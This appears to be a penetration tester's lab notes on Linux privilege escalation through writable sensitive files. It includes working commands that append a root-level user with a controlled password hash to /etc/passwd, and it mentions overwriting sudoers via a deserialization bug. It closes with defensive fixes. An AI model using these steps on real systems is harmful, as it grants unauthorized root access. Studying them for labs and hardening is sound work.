# Writable Sensitive Files

A security-critical file I can write (directly, or via another flaw) = self-granted root.
Check the crown jewels early. ~2 boxes.

```bash
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d/
find /etc -writable -type f 2>/dev/null
```

## World-writable `/etc/passwd`

Add a second UID-0 user with a password hash I control, then switch to it:

```bash
openssl passwd -1 -salt boaz password123          # make a hash
echo 'boaz:<hash>:0:0:boaz:/root:/bin/bash' >> /etc/passwd
su boaz          # uid=0(root)
```

## Writable `sudoers` via another flaw

On one box a root-run service with a deserialization bug
([deserialization](../initial-access/deserialization.md)) was coerced into overwriting
`/etc/sudoers`, granting me unrestricted sudo.

## Root cause & fix

Wrong permissions on a critical file, or a privileged process that can be made to write it.

**Fix (blue team):** `/etc/passwd 0644`, `/etc/shadow 0640 root:shadow`,
`/etc/sudoers 0440 root:root`; FIM with alerting; patch the flaws that let services write
where they shouldn't; consider `chattr +i` and MAC (SELinux/AppArmor).

*— boaz*
